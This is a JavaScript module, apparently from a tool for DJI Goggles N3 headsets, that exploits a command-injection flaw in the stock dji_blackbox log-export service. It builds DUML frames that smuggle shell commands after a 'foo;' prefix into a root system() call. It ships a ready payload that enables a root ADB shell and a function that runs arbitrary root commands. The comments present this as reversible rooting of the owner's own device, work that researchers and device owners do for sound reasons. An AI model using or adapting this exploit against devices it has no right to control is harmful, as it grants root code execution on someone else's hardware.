import { encodeFrame, FrameDecoder } from "../protocol/duml.js";

/**
 * Goggles N3 (`zv300`): identity, the stock `dji_blackbox` log-export entry and
 * session-only root ADB.
 *
 * Measured on an N3, firmware 01.00.0900, build 29024. Nothing here writes to
 * `/system` and nothing is made persistent: the USB composition is a runtime
 * property, so a reboot is the undo. See `docs/n3.md` for the evidence and for
 * what is still open.
 */

/** Stock-mode USB identity. The N3 shares it with the Goggles2. */
export const N3_USB = Object.freeze({
  vendorId: 0x2ca3,
  productIdStock: 0x0020,
  stockStreamInterface: 4,
});

/** Model string in the `00/01` identity reply that marks the N3. */
export const N3_MODEL_MARKER = "zv300";

/** `dji_blackbox` on the internal bus. It only answers sender 0x0a. */
export const BLACKBOX = Object.freeze({
  sender: 0x0a,
  receiver: 0x5d,
  commandSet: 0x19,
  commandId: 0x31,
});

/** Reply codes of the external log-export handler. */
export const LOG_EXPORT = Object.freeze({
  ok: 0x00,
  shellRan: 0xe8,
  busy: 0xd7,
  noHandler: 0xe0,
});

/** `00/01` get-version, as used for the Goggles2. */
const IDENTITY = Object.freeze({ sender: 0x2a, receiver: 0xbc, commandSet: 0x00, commandId: 0x01 });

/** Read-only probe. The handler's dedup compares against the first string. */
export const PROBE_STRING = "foo";

/**
 * Second step: `foo;true` runs a no-op through the same path. A `00` reply
 * proves the shell metacharacters still reach `system()`; firmware 01.00.1000
 * and later added a character whitelist that stops them.
 */
export const INJECTION_CHECK = "foo;true";

/**
 * One shell line that gives this boot a root ADB shell.
 *
 * `dji_blackbox` runs the client string unquoted through `system()` as uid 0 in
 * `u:r:dji_services:s0`, so the `;` starts our commands. Port 5037 is freed
 * first because `adbd` aborts when it cannot install its smart-socket listener.
 * The composition change re-enumerates USB, which is why the reply usually never
 * arrives: the link dies before `system()` returns.
 */
export const ENABLE_ADB_COMMAND =
  "foo;/system/bin/adb kill-server" +
  ";setprop service.adb.root 1" +
  ";setprop sys.usb.config none;sleep 2" +
  ";setprop sys.usb.config rndis,mass_storage,bulk,acm,adb";

const MAX_CLIENT_STRING = 254;
const DEFAULT_REPLY_TIMEOUT_MS = 2500;

export class N3Error extends Error {}

/**
 * Builds the log-export payload:
 * `01 02 00 <len> <client string> 00`.
 *
 * `payload[1]` must be 2 (the v2 path is the one that calls `system()`), the
 * length byte must be non-zero, and the copy itself stops at the NUL.
 */
export function buildLogExportPayload(clientString) {
  const bytes = new TextEncoder().encode(clientString);
  if (bytes.byteLength === 0 || bytes.byteLength > MAX_CLIENT_STRING) {
    throw new N3Error(`The client string must be 1 to ${MAX_CLIENT_STRING} bytes.`);
  }
  const payload = new Uint8Array(5 + bytes.byteLength);
  payload.set([0x01, 0x02, 0x00, bytes.byteLength], 0);
  payload.set(bytes, 4);
  payload[payload.length - 1] = 0;
  return payload;
}

/** True when a `00/01` reply carries the N3 model string. */
export function isN3Identity(payload) {
  if (!payload?.length) return false;
  return asciiOf(payload).toLowerCase().includes(N3_MODEL_MARKER);
}

/** Human wording for a log-export reply code. */
export function describeReply(code) {
  switch (code) {
    case LOG_EXPORT.ok:
      return "the injected command ran";
    case LOG_EXPORT.shellRan:
      return "the handler is alive (shell ran, grep found nothing)";
    case LOG_EXPORT.busy:
      return "the exporter is busy";
    case LOG_EXPORT.noHandler:
      return "no log-export handler at 0x19/0x31";
    default:
      return code === null ? "no reply" : `unexpected reply 0x${code.toString(16)}`;
  }
}

/**
 * Talks to the stock DUML pipe. Sends from 0x0a, which is the only sender the
 * blackbox service answers.
 */
export class N3Session {
  #link;
  #decoder = new FrameDecoder();
  #sequence = 0xe000;
  #listeners = new Set();

  constructor(link) {
    this.#link = link;
  }

  onFrame(listener) {
    this.#listeners.add(listener);
    return () => this.#listeners.delete(listener);
  }

  /** Reads the `00/01` identity reply and says whether it is an N3. */
  async identify(timeoutMs = DEFAULT_REPLY_TIMEOUT_MS) {
    const reply = await this.#request(
      IDENTITY.sender,
      IDENTITY.receiver,
      IDENTITY.commandSet,
      IDENTITY.commandId,
      undefined,
      timeoutMs,
    );
    return {
      raw: reply,
      text: reply ? asciiOf(reply) : "",
      isN3: isN3Identity(reply),
    };
  }

  /** Read-only probe: confirms the handler without running anything. */
  async probe(timeoutMs = DEFAULT_REPLY_TIMEOUT_MS) {
    return this.#runLogExport(PROBE_STRING, timeoutMs);
  }

  /** `foo;true`: proves that injected shell metacharacters still execute. */
  async confirmInjection(timeoutMs = DEFAULT_REPLY_TIMEOUT_MS) {
    return this.#runLogExport(INJECTION_CHECK, timeoutMs);
  }

  /**
   * Runs a command through the handler. The string must start with the `foo`
   * prefix the handler deduplicates on.
   */
  async runCommand(clientString, timeoutMs = DEFAULT_REPLY_TIMEOUT_MS) {
    if (!clientString.startsWith(PROBE_STRING)) {
      throw new N3Error(`The client string must start with "${PROBE_STRING}".`);
    }
    return this.#runLogExport(clientString, timeoutMs);
  }

  /**
   * Gives this boot a root ADB shell. Expect the USB link to disappear: the
   * composition change re-enumerates the gadget before the reply can be sent.
   */
  async enableSessionAdb(timeoutMs = 6000) {
    return this.#runLogExport(ENABLE_ADB_COMMAND, timeoutMs);
  }

  async #runLogExport(clientString, timeoutMs) {
    const payload = buildLogExportPayload(clientString);
    const reply = await this.#request(
      BLACKBOX.sender,
      BLACKBOX.receiver,
      BLACKBOX.commandSet,
      BLACKBOX.commandId,
      payload,
      timeoutMs,
    );
    const code = reply?.length ? reply[0] : null;
    return { code, status: describeReply(code), payload: reply };
  }

  async #request(sender, receiver, commandSet, commandId, payload, timeoutMs) {
    const sequence = this.#sequence;
    this.#sequence = (this.#sequence + 1) & 0xffff;
    const frame = encodeFrame({ sender, receiver, sequence, commandSet, commandId, payload });
    await this.#link.write(frame);
    this.#emit("sent", frame);

    const deadline = performance.now() + timeoutMs;
    while (performance.now() < deadline) {
      const reply = this.#decoder.next();
      if (!reply) {
        const chunk = await this.#link.read(Math.max(50, deadline - performance.now()));
        if (chunk?.length) this.#decoder.append(chunk);
        continue;
      }
      this.#emit("received", reply.raw);
      if (reply.commandSet === commandSet && reply.commandId === commandId) return reply.payload;
    }
    return null;
  }

  #emit(direction, bytes) {
    for (const listener of this.#listeners) listener({ direction, bytes });
  }
}

function asciiOf(bytes) {
  return Array.from(bytes, (byte) => (byte >= 0x20 && byte < 0x7f ? String.fromCharCode(byte) : " ")).join("").trim();
}
